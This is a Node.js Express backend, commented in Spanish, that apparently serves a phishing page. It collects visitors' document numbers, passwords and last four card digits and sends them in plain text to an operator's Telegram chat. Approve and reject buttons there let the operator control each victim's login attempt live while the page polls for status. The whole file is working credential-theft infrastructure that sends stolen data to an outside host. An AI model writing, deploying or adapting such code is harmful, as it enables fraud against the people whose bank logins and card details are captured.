oconst express = require('express');
const cors = require('cors');
const fetch = require('node-fetch');

const app = express();
app.use(cors());
app.use(express.json());

const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// Render expone automáticamente RENDER_EXTERNAL_URL cuando el servicio es público.
// Si usas un dominio personalizado, puedes definir PUBLIC_URL manualmente.
const PUBLIC_URL = (process.env.PUBLIC_URL || process.env.RENDER_EXTERNAL_URL || '').replace(/\/$/, '');

// Almacén temporal en memoria de solicitudes
const solicitudes = new Map();

// Función para registrar el webhook automáticamente
async function registrarWebhook() {
    if (!TELEGRAM_TOKEN) {
        console.warn('⚠️ TELEGRAM_TOKEN no definido. No se registrará el webhook.');
        return;
    }
    if (!PUBLIC_URL) {
        console.warn('⚠️ No se detectó PUBLIC_URL / RENDER_EXTERNAL_URL. Webhook no registrado.');
        return;
    }

    const webhookUrl = `${PUBLIC_URL}/api/telegram-webhook`;
    try {
        const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/setWebhook`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ url: webhookUrl })
        });
        const data = await res.json();
        if (data.ok) {
            console.log(`✅ Webhook registrado correctamente: ${webhookUrl}`);
        } else {
            console.error('❌ Error al registrar webhook:', data.description);
        }
    } catch (err) {
        console.error('❌ Error de red al registrar webhook:', err.message);
    }
}

// 1. Crear solicitud y enviar a Telegram
app.post('/api/solicitud', async (req, res) => {
    try {
        const { tipo, documento, clave, ultimos4 } = req.body;
        const id = Date.now().toString();

        solicitudes.set(id, { estado: 'pendiente' });

        const texto = `🔔 *Nueva Solicitud de Ingreso*\n\n` +
                      `🆔 *ID:* \`${id}\`\n` +
                      `📄 *Documento:* ${documento}\n` +
                      `🔑 *Clave:* \`${clave}\`\n` +
                      (ultimos4 ? `💳 *Últimos 4:* ${ultimos4}\n` : '');

        const keyboard = {
            inline_keyboard: [[
                { text: "✅ Aceptar", callback_data: `aceptar:${id}` },
                { text: "❌ Rechazar", callback_data: `rechazar:${id}` }
            ]]
        };

        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: texto,
                parse_mode: 'Markdown',
                reply_markup: keyboard
            })
        });

        res.json({ id });
    } catch (err) {
        console.error('Error en /api/solicitud:', err);
        res.status(500).json({ error: 'Error interno' });
    }
});

// 2. Polling de estado
app.get('/api/estado/:id', (req, res) => {
    const solicitud = solicitudes.get(req.params.id);
    if (!solicitud) return res.status(404).json({ estado: 'no_encontrado' });
    res.json({ estado: solicitud.estado });
});

// 3. Webhook de Telegram para recibir clics en botones
app.post('/api/telegram-webhook', async (req, res) => {
    try {
        const callback = req.body.callback_query;
        if (!callback) return res.sendStatus(200);

        const [accion, id] = (callback.data || '').split(':');
        const solicitud = solicitudes.get(id);
        if (!solicitud) return res.sendStatus(200);

        if (accion === 'aceptar') {
            solicitud.estado = 'aceptado';
        } else if (accion === 'rechazar') {
            solicitud.estado = 'rechazado';
        }

        // Responder a Telegram
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                callback_query_id: callback.id,
                text: `Estado: ${solicitud.estado}`
            })
        });

        // Quitar botones del mensaje
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                message_id: callback.message.message_id,
                reply_markup: { inline_keyboard: [] }
            })
        });

        res.sendStatus(200);
    } catch (err) {
        console.error('Error en webhook:', err);
        res.sendStatus(200); // Siempre 200 para que Telegram no reintente en bucle
    }
});

// Ruta de salud opcional
app.get('/', (req, res) => res.send('Backend activo'));

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`🚀 Servidor corriendo en puerto ${PORT}`);
    await registrarWebhook();
});
